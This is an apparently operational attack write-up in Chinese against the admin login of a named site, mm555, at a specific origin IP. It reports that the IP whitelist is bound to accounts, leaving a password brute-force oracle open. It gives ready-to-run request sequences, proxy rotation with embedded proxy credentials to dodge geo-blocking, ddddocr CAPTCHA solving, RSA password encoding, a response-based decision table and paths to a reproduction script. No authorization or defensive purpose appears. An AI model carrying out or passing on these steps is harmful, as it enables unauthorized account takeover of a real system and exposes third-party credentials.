# 结论
mm555 同后缀管理线（本例 30107071-xy8.mm555.co，源站 216.250.97.6）的登录 IP 白名单是「账号级」判定，非站点级：会员账号 mp555 在管理线的 AjaxLogin 能直接到达口令校验层（回「用户名或密码不正确!」），而 admin 账号同协议同出口被 IP 层硬拒（回「登入的IP无效!」39B）。即：管理线不设站点级 IP 门槛，白名单只绑在特定账号上——持任意会员账号即可穿过 IP 层打管理线的口令爆破/校验 oracle。

# 前置条件
1. 干净出口：CliProxy region-TW（网关 http://hcsu1286798-region-TW-sid-<随机串>-t-15:ddf168@us2.cliproxy.io:3010），每发换 sid=换 IP。requests 经该网关会 SSLEOFError，必须 curl。
2. 直连源站：curl --resolve 30107071-xy8.mm555.co:443:216.250.97.6。
3. 验证码：GET /Free/VCode?_=0.1（Referer: https://<管理线域名>/Member/Login）→ 200 image/Jpeg ~1622B 四位验证码，ddddocr 识别即可。
4. RSA：登录页 textarea#pubkey 的 1024-bit RSA 公钥，password 字段用 PKCS1_v1_5 加密 + base64。
5. 目标会员账号的 TOTP 种子（mfacode 字段；无 TOTP 的账号留空/试空值）。

# 请求/命令
1) GET https://216.250.97.6/ → 200/8364B <title>管理员登录</title>（证明出口未被 geo 拦）
2) GET https://216.250.97.6/Free/VCode?_=0.1
   Host: 30107071-xy8.mm555.co
   Referer: https://30107071-xy8.mm555.co/Member/Login
   → 200 image/Jpeg 四位验证码
3) POST https://216.250.97.6/Member/AjaxLogin?_=0.2
   Host: 30107071-xy8.mm555.co
   Content-Type: application/x-www-form-urlencoded

   account=mp555&password=<RSA-b64>&code=<vcode>&mfacode=<TOTP>
   → 200 49B {"State":-1,"Msg":"用户名或密码不正确!"}

# 判据（三层状态机）
- 200/39B {"State":-1,"Msg":"登入的IP无效!"} = 账号级 IP 白名单拒绝（先于口令校验）→ 该账号绑白名单。
- 200/49B {"State":-1,"Msg":"用户名或密码不正确!"} = 已穿过 IP 白名单层、到达口令校验 → 该账号无账号级白名单（或当前出口在其白名单内）。
- State:5 = 验证码错（不锁号），重新取码即可。
- 403/1156xB 几何页 = 出口被 geo 拦，换 sid 重打，与账号无关。

# 失败时的常见原因
1. 全部请求回 403/1160xB：出口被判非放行区，每发换 sid 或换 region。
2. mp555 用会员线口令打管理线回「用户名或密码不正确!」：账号在管理线存在但口令与会员线不同（同一口令跨线不通），需另取该账号的管理端口令或 admin 的真实白名单出口。
3. 验证码识别失败连环 State:5：换 ddddocr 或列投影投票 OCR，每发换验证码。
4. code=000/SSLEOFError：CliProxy sid 失活，换 sid。

# 复现脚本
平台容器 task23/i23_exp/admlogin.py（python3 + curl CliProxy 每发换 sid + /Free/VCode ddddocr + RSA PKCS1_v1_5）；产物 /opt/artex/data/tasks/23/i23_exp/admlogin.log、T1_r*.json、T1_base.html；admin 对照响应落盘 R_L1..L8.txt。